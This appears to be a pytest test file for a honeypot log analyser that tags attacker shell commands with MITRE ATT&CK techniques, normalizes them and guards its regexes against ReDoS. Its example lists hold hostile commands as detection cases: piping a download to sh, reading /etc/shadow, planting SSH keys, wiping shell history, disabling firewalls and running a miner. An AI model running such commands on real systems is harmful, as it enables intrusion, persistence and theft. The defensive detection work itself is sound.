"""Tests for rules.py: every rule, the normalizer, and the ReDoS guard.

Run from the repo root:  python -m pytest services/attack-rules
"""

from __future__ import annotations

import re
import sys
import time
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

import rules

# technique -> (commands it must match, commands it must not match).
# Documentation IPs only (198.51.100.0/24, 203.0.113.0/24).
EXAMPLES = {
    "T1082": (
        [
            "uname -a",
            "cat /proc/cpuinfo",
            "nproc",
            "lscpu | grep Model",
            "free -m",
            "cat /etc/os-release",
        ],
        ["echo unamed", "cat uname.txt"],
    ),
    "T1033": (["whoami", "id", "/usr/bin/whoami"], ["echo hidden", "idle"]),
    "T1057": (["ps aux", "top -bn1", "ps -ef | grep miner"], ["echo psst", "tops"]),
    "T1016": (
        ["ifconfig", "ip a", "ip route", "cat /etc/resolv.conf"],
        ["echo ipad", "ip"],
    ),
    "T1049": (["netstat -plant", "ss -tunlp"], ["echo assess"]),
    "T1083": (["ls -la", "find / -name '*.conf'", "/bin/ls"], ["echo also", "finder"]),
    "T1087.001": (["cat /etc/passwd", "getent passwd"], ["echo passwords"]),
    "T1003.008": (["cat /etc/shadow", "cp /etc/gshadow /tmp/x"], ["echo shadowing"]),
    "T1105": (
        [
            "wget http://198.51.100.7/x.sh",
            "curl -O http://198.51.100.7/a",
            "/usr/bin/wget -q x",
            "tftp -g -r x 198.51.100.7",
        ],
        ["echo wgetting", "cat curl.txt"],
    ),
    "T1059.004": (
        [
            "./x.sh",
            "chmod +x a; ./a",
            "curl -s http://198.51.100.7/i | sh",
            "sh x.sh",
            "bash -c 'id'",
        ],
        ["echo sh", "sh", "cat ./"],
    ),
    "T1059.006": (["python3 -c 'import os'", "python -c 1"], ["python3 script.py"]),
    "T1098.004": (
        ["echo ssh-rsa AAAA >> ~/.ssh/authorized_keys", "cat .ssh/authorized_keys2"],
        ["echo ssh"],
    ),
    "T1053.003": (
        ["crontab -l", "echo '* * * * * x' > /etc/cron.d/x", "ls /var/spool/cron"],
        ["echo cron"],
    ),
    "T1543.002": (
        ["systemctl enable x.service", "cp x /etc/systemd/system/x.service"],
        ["systemctl status sshd"],
    ),
    "T1136.001": (["useradd -m bob", "adduser alice"], ["echo useradding"]),
    "T1098": (
        ["echo 'root:pass' | chpasswd", "passwd root", "usermod -aG sudo bob"],
        ["cat /etc/passwd"],
    ),
    "T1140": (
        [
            "echo aGVsbG8= | base64 -d",
            "base64 --decode x",
            "xxd -r -p x",
            "openssl enc -d -in x",
        ],
        ["base64 x"],
    ),
    "T1070.003": (
        [
            "history -c",
            "unset HISTFILE",
            "export HISTFILE=/dev/null",
            "rm -f ~/.bash_history",
            "rm -rf /root/.bash_history",
            "rm ~/.bash_history",
            "> .bash_history",
            "> ~/.bash_history",
            "cat /dev/null > ~/.bash_history",
            "echo hi >> x.bash_history",
        ],
        ["cat .bash_history", "ls -la ~/.bash_history", "history"],
    ),
    "T1222.002": (["chmod 777 x", "chmod +x x", "chattr -i /etc/x"], ["echo chmodded"]),
    "T1562.001": (
        [
            "setenforce 0",
            "ufw disable",
            "iptables -F",
            "systemctl stop firewalld",
            "service apparmor stop",
        ],
        ["iptables -L", "systemctl stop nginx"],
    ),
    "T1070.004": (["rm -rf /tmp/x", "shred -u x"], ["echo firm", "cat rm.txt"]),
    "T1496": (
        [
            "./xmrig -o stratum+tcp://pool:3333",
            "nohup ./minerd &",
            "x --donate-level 1",
        ],
        ["echo mining"],
    ),
}


def test_every_rule_has_examples():
    assert {rule.id for rule in rules.COMMAND_RULES} == set(EXAMPLES)


@pytest.mark.parametrize("technique", sorted(EXAMPLES))
def test_rule_examples(technique):
    positives, negatives = EXAMPLES[technique]
    for command in positives:
        assert technique in {r.id for r in rules.match_command(command)}, command
    for command in negatives:
        assert technique not in {r.id for r in rules.match_command(command)}, command


def test_rules_are_well_formed():
    ids = [rule.id for rule in rules.COMMAND_RULES]
    assert len(ids) == len(set(ids)), "one rule per technique"
    for rule in rules.COMMAND_RULES:
        assert re.fullmatch(r"T\d{4}(?:\.\d{3})?", rule.id)
        assert rule.severity in rules.SEVERITY_POINTS
        assert rule.tactic == rule.tactic.lower() and " " not in rule.tactic


# --- ReDoS guard -------------------------------------------------------------
# 1. Static: no unbounded repeat inside another unbounded repeat (the shape
#    behind catastrophic backtracking, like (a+)+ or (.*)*).
# 2. Timing: every pattern runs on hostile 4 KB inputs in well under a second.

try:
    from re import _constants as _c
    from re import _parser as _p
except ImportError:  # Python < 3.11
    import sre_constants as _c  # type: ignore[no-redef]
    import sre_parse as _p  # type: ignore[no-redef]

_REPEATS = {
    _c.MAX_REPEAT,
    _c.MIN_REPEAT,
    getattr(_c, "POSSESSIVE_REPEAT", _c.MAX_REPEAT),
}


def _nested_unbounded(items, inside_unbounded=False) -> bool:
    for op, av in items:
        if op in _REPEATS:
            _low, high, sub = av
            unbounded = high == _c.MAXREPEAT
            if unbounded and inside_unbounded:
                return True
            if _nested_unbounded(sub, inside_unbounded or unbounded):
                return True
        elif op == _c.SUBPATTERN:
            if _nested_unbounded(av[-1], inside_unbounded):
                return True
        elif op == _c.BRANCH:
            if any(_nested_unbounded(branch, inside_unbounded) for branch in av[1]):
                return True
        elif op in (_c.ASSERT, _c.ASSERT_NOT) and _nested_unbounded(
            av[1], inside_unbounded
        ):
            return True
    return False


def _all_patterns():
    normalizers = [
        rules._URL,
        rules._IPV4,
        rules._IPV6,
        rules._HEX,
        rules._B64,
        rules._PATH,
        rules._FILE,
        rules._NUM,
    ]
    return [(rule.id, rule.pattern) for rule in rules.COMMAND_RULES] + [
        (p.pattern[:20], p) for p in normalizers
    ]


@pytest.mark.parametrize("name, pattern", _all_patterns())
def test_no_nested_unbounded_repeats(name, pattern):
    assert not _nested_unbounded(_p.parse(pattern.pattern, pattern.flags)), (
        f"{name} may backtrack catastrophically"
    )


def test_the_static_check_catches_bad_patterns():
    for bad in [r"(a+)+$", r"(.*)*x", r"(?:\w+\s?)+$"]:
        assert _nested_unbounded(_p.parse(bad))


# Hostile inputs, as (prefix, repeated unit): each is built at any size, so
# the same input can be timed at 1 KB and at 4 KB.
HOSTILE = [
    ("", "a"),
    ("", " "),
    ("", "/"),
    ("", "-"),
    ("", ">"),
    ("", "> "),
    ("", "./"),
    ("", "rm "),
    ("", "rm -"),
    ("", "sh "),
    ("> ", "a"),
    ("rm -", "a"),
    ("", "1."),
    ("", "a:"),
    ("", "A1+"),
    ("http://", "a"),
]


def _hostile(prefix: str, unit: str, size: int) -> str:
    return (prefix + unit * size)[:size]


def _seconds(pattern, text: str, loops: int = 5) -> float:
    """Best of 3, per call, of search() and sub() on `text`."""
    best = float("inf")
    for _ in range(3):
        start = time.perf_counter()
        for _ in range(loops):
            pattern.search(text)
            pattern.sub("", text)
        best = min(best, (time.perf_counter() - start) / loops)
    return best


@pytest.mark.parametrize("name, pattern", _all_patterns())
def test_patterns_are_fast_on_hostile_input(name, pattern):
    for prefix, unit in HOSTILE:
        assert _seconds(pattern, _hostile(prefix, unit, 4096), loops=1) < 0.05, (
            f"{name} is slow on {unit!r}"
        )


# Polynomial backtracking (a quadratic pattern) has no nested repeat, so the
# static check can't see it. Its time grows about 16x when the input grows 4x;
# a linear pattern's grows about 4x. Comparing 1 KB with 4 KB of the same input
# catches it on any machine, however fast (review of #27).
MAX_GROWTH = 8
TOO_FAST_TO_MATTER = 0.0002  # seconds per call at 4 KB


def _growth(pattern, prefix: str, unit: str) -> float | None:
    small = _seconds(pattern, _hostile(prefix, unit, 1024))
    large = _seconds(pattern, _hostile(prefix, unit, 4096))
    if large < TOO_FAST_TO_MATTER:
        return None  # timer noise would dominate, and it's fast anyway
    return large / small


@pytest.mark.parametrize("name, pattern", _all_patterns())
def test_patterns_grow_linearly(name, pattern):
    for prefix, unit in HOSTILE:
        growth = _growth(pattern, prefix, unit)
        assert growth is None or growth < MAX_GROWTH, (
            f"{name} grows {growth:.1f}x on {unit!r}: quadratic?"
        )


def test_the_growth_check_catches_a_quadratic_pattern():
    # The T1070.003 pattern before the fix.
    old = re.compile(r"(?:\brm|>)\s*(?:-\w+\s+)?[^\s;|&]*\.bash_history\b")
    assert _growth(old, "", ">") > MAX_GROWTH


def test_only_the_first_4kb_is_matched():
    assert rules.match_command("x" * 4096 + " wget") == []
    assert [r.id for r in rules.match_command("x" * 4090 + " wget")] == ["T1105"]


# --- analyse() ---------------------------------------------------------------


def _cmd(text, ts="2026-12-01T08:15:00Z"):
    return {"eventid": "cowrie.command.input", "ts": ts, "data": {"input": text}}


def _ev(eventid, ts="2026-12-01T08:14:00Z", **data):
    return {"eventid": eventid, "ts": ts, "data": data}


def test_proposal_example_session():
    events = [
        _ev("cowrie.login.failed"),
        _ev("cowrie.login.success", username="root", password="admin"),
        _cmd("uname -a", "2026-12-01T08:15:01Z"),
        _cmd(
            "cd /tmp; wget http://198.51.100.7/x.sh; chmod +x x.sh; ./x.sh",
            "2026-12-01T08:15:02Z",
        ),
        _cmd("echo ssh-rsa AAAA >> ~/.ssh/authorized_keys", "2026-12-01T08:15:03Z"),
        _cmd("echo hello", "2026-12-01T08:15:04Z"),
        _ev(
            "cowrie.session.file_download",
            "2026-12-01T08:15:02Z",
            url="http://198.51.100.7/x.sh",
        ),
    ]
    result = rules.analyse(events)
    ids = [t["id"] for t in result["techniques"]]
    assert {"T1078", "T1082", "T1105", "T1059.004", "T1222.002", "T1098.004"} <= set(
        ids
    )
    assert "T1110.001" not in ids  # only 1 failed login
    assert result["commands_total"] == 4 and result["commands_matched"] == 3
    assert result["unmatched"] == ["echo hello"]
    assert result["technique_points"] == rules.TECHNIQUES_CAP
    # high severity first
    assert rules.severity(ids[0]) == "high"
    # evidence is the command that matched first
    t1105 = next(t for t in result["techniques"] if t["id"] == "T1105")
    assert t1105["evidence"].startswith("cd /tmp; wget")
    assert set(t1105) == {"id", "name", "tactic", "evidence"}


def test_brute_force_needs_five_failures():
    four = [_ev("cowrie.login.failed") for _ in range(4)]
    assert rules.analyse(four)["techniques"] == []
    five = rules.analyse(four + [_ev("cowrie.login.failed")])
    assert five["techniques"] == [
        {
            "id": "T1110.001",
            "name": "Brute Force: Password Guessing",
            "tactic": "credential-access",
            "evidence": "5 failed logins",
        }
    ]
    assert five["technique_points"] == 2


def test_download_event_alone_is_ingress_transfer():
    result = rules.analyse([_ev("cowrie.session.file_upload", filename="x.bin")])
    assert result["techniques"][0]["id"] == "T1105"
    assert result["techniques"][0]["evidence"] == "file_upload: x.bin"


def test_evidence_is_truncated():
    result = rules.analyse([_cmd("wget " + "a" * 1000)])
    assert len(result["techniques"][0]["evidence"]) == rules.MAX_EVIDENCE


@pytest.mark.parametrize(
    "event",
    [
        {"eventid": "cowrie.command.input"},
        {"eventid": "cowrie.command.input", "data": "not a dict"},
        {"eventid": "cowrie.command.input", "data": {"input": 42}},
        {"eventid": "cowrie.command.input", "data": {"input": "   "}},
        {"eventid": None},
        {},
    ],
)
def test_malformed_events_are_skipped(event):
    result = rules.analyse([event])
    assert result["commands_total"] == 0 and result["techniques"] == []


def test_a_login_is_tagged_but_not_counted_twice():
    # The session score gives a login its own 15 points (review of #27).
    result = rules.analyse([_ev("cowrie.login.success")])
    assert [t["id"] for t in result["techniques"]] == ["T1078"]
    assert result["technique_points"] == 0


def test_points_add_up_and_cap():
    assert rules.technique_points([{"id": "T1082"}, {"id": "T1140"}]) == 7
    assert (
        rules.technique_points([{"id": t} for t in ("T1105", "T1059.004", "T1098.004")])
        == 25
    )


# --- normalization -------------------------------------------------------------


def test_data_contract_example():
    command = "cd /tmp; wget http://198.51.100.7/x.sh; chmod 777 x.sh; sh x.sh"
    assert (
        rules.normalize(command) == "cd <PATH>; wget <URL>; chmod 777 <PATH>; sh <PATH>"
    )


@pytest.mark.parametrize(
    "command, expected",
    [
        ("ping 203.0.113.9", "ping <IP>"),
        ("nc 203.0.113.9:4444", "nc <IP>"),
        ("ping6 2001:db8::1", "ping6 <IP>"),
        ("ping6 2001:db8:0:0:0:0:0:1", "ping6 <IP>"),
        ("echo 0123456789abcdef0123", "echo <BLOB>"),
        ("echo aGVsbG8gd29ybGQgZnJvbSBtZQ== | base64 -d", "echo <BLOB> | base64 -d"),
        (
            "echo abcdefghijklmnopqrstuvwxyz",
            "echo abcdefghijklmnopqrstuvwxyz",
        ),  # plain words stay
        ("sleep 123456", "sleep <NUM>"),
        ("sleep 300", "sleep 300"),
        ("cat   ./a.sh\t\t~/b", "cat <PATH> <PATH>"),
        ("", ""),
    ],
)
def test_normalize(command, expected):
    assert rules.normalize(command) == expected


def test_normalized_variants_share_one_pattern():
    a = rules.normalize("wget http://198.51.100.7/a.sh -O /tmp/a.sh")
    b = rules.normalize("wget http://203.0.113.200/zz.sh -O /var/tmp/qq.sh")
    assert a == b and rules.pattern_hash(a) == rules.pattern_hash(b)
    assert len(rules.pattern_hash(a)) == 16


def test_patterns_are_capped():
    assert len(rules.normalize("echo " + "word " * 500)) == rules.MAX_PATTERN
